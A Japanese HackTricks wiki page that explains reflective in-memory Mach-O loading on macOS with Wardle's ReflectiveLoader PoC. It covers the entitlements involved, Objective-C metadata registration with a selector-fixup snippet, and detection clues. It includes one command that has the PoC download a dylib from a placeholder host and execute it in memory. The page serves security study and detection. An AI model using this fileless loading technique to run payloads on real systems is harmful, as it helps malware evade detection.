# <span class="translation-source-anchor" id="reflective-mach-o-loading-on-macos"></span>macOSでのリフレクティブMach-Oローディング

{{#include ../../../banners/hacktricks-training.md}}

リフレクティブローダーは、プロセス内にすでにあるバイト列からMach-Oイメージをマッピングし、システムローダーにペイロードファイルを開かせることなくリンクして初期化子を実行します。これは**プロセス内コード実行**であり、権限昇格でもリモートプロセスへのインジェクション機能でもありません。<sup>[[2]](#references)</sup>

最近のmacOSでは、従来の`NSCreateObjectFileImageFromMemory`/`NSLinkModule`経路はイメージをディスクに書き込みます。ReflectiveLoaderは代わりに、古いAppleのdyldローディングコードを埋め込んでいます。WardleはmacOS 15および26でこれを実証しました。<sup>[[2]](#references)[[3]](#references)</sup>

ローダーがHardened Runtimeを使用する場合、署名されていないメモリ内コードには、`com.apple.security.cs.allow-unsigned-executable-memory`や`com.apple.security.cs.disable-executable-page-protection`などの実行可能メモリ例外が必要です。そうでなければ、コード署名の強制により実行がブロックされます。これはローダーの署名に関する制約であり、権限昇格機能ではありません。[macOSエンタイトルメントのリファレンス](../macos-security-protections/macos-dangerous-entitlements.md#comapplesecuritycsallow-unsigned-executable-memory)を参照してください。<sup>[[2]](#references)</sup>

PoCでは、raw Mach-Oの**バンドル、フレームワーク、またはdylib**を配信するURLを指定します。その`main.mm`は、ダウンロードしたデータが空の場合に拒否し、`LC_DYLD_CHAINED_FIXUPS`を使用するペイロードはサポートされないと明記しています。ローカルパス名も受け付けますが、その入力方法はファイルレスのワークフローではありません。URL形式では、バイト列を`NSData`に読み込み、そのバッファーと長さを`custom_dlopen_from_memory`に渡します。<sup>[[4]](#references)</sup>

```bash
./PoC 'https://example.invalid/payload.dylib'
```

埋め込まれたローダーは`ImageLoaderMachO::instantiateFromMemory`を呼び出し、その後`image->link`を実行します。Objective-Cメタデータは、コンストラクターを実行する`image->runInitializers`の**後にリンクし、その前に**登録します。<sup>[[5]](#references)</sup> 登録しないと、Objective-Cメッセージを送信するコンストラクターは、`unrecognized selector sent to instance`エラーになることがあります。<sup>[[3]](#references)</sup> [dyldの通常のイメージ読み込みフロー](macos-library-injection/macos-dyld-process.md#flow)を参照し、[Mach-Oセクションのリファレンス](../macos-files-folders-and-binaries/universal-binaries-and-mach-o-format.md#objective-c-common-sections)も参照してください。

## <span class="translation-source-anchor" id="activating-objective-c-metadata"></span>Objective-Cメタデータの有効化

通常のdyldローディングとは異なり、古いイメージローダーを埋め込んでも、ペイロードのObjective-Cメタデータが自動的に`libobjc`から利用可能になるわけではありません。<sup>[[3]](#references)</sup> LLVM JITの手法を応用し、マッピング済みの`__DATA`および`__DATA_CONST`のObjective-Cセクションをスキャンし、コンストラクターが実行される前に、次の手順を行います。<sup>[[1]](#references)[[5]](#references)[[6]](#references)</sup>

1. `__objc_selrefs`を`sizeof(SEL)`単位で走査します。nullでない各セレクターの名前を`sel_getName`で取得し、`sel_registerName`に渡して、セクション内のポインターを正規の`SEL`に置き換えます。
2. `__objc_classlist`からクラスを収集し、スーパークラスの依存関係を先に解決してから`objc_readClassPair`で登録します。
3. `__objc_classrefs`および`__objc_superrefs`内の参照を、登録済みクラスまたはメタクラスに書き換え、`__objc_catlist`からカテゴリメソッドをアタッチします。

たとえば、`ObjCRuntime.cpp`のセレクター修復処理は次の処理と同等です。<sup>[[6]](#references)</sup>

```objectivec
for (uint8_t *cursor = sectionStart;
     cursor < sectionStart + selRefsSectionSize;
     cursor += sizeof(SEL)) {
    SEL *selector = (SEL *)cursor;
    if (*selector == NULL) continue;
    *selector = sel_registerName(sel_getName(*selector));
}
```

このPoCはObjective-Cランタイムの内部動作に依存しており、すべてのMach-O形式機能をサポートするものではありません。そのため、登録コードは汎用のドロップインローダーではなく、実装の参考例です。<sup>[[1]](#references)[[4]](#references)[[6]](#references)</sup> 登録は、ペイロードで定義されたクラスだけでなく、参照されるAppleのクラスやメソッドにも必要です。また、ペイロードで定義されたクラスにも必要です。<sup>[[3]](#references)</sup>

著者のテストでは、リフレクティブに読み込まれたイメージは`dyld_all_image_infos`に表示されません。代わりに、匿名の実行可能マッピングが`vmmap`で名前のない`dylib`領域として表示されることがあります。サンプリングされたフレームは`<unknown binary>`として表示されることがあります。これらは検査の手がかりであり、このローダーによるものと確実に特定できるわけではありません。また、別のプロセスのタスク情報へのアクセスにはエンタイトルメントによる制限があります。プロセスへのアクセス制約については、[macOSのメモリダンプ](../macos-files-folders-and-binaries/macos-memory-dumping.md)を参照してください。<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [macOSにおけるLLVM JIT、Objective-C、Swift：知識のダンプ](https://stanislaw.github.io/2018-09-03-llvm-jit-objc-and-swift-knowledge-dump.html)
- [2] [macOSでリフレクティブなコード読み込みを復元する（パートI）](https://objective-see.org/blog/blog_0x7C.html)
- [3] [macOSでリフレクティブなコード読み込みを復元する（パートII）](https://objective-see.org/blog/blog_0x82.html)
- [4] [ReflectiveLoader PoC main.mm](https://github.com/pwardle/ReflectiveLoader/blob/main/PoC/PoC/main.mm)
- [5] [ReflectiveLoader custom_dlfcn.cpp](https://github.com/pwardle/ReflectiveLoader/blob/main/loader/src/custom_dlfcn.cpp)
- [6] [ReflectiveLoader ObjCRuntime.cpp](https://github.com/pwardle/ReflectiveLoader/blob/main/loader/src/ObjCRuntime.cpp)
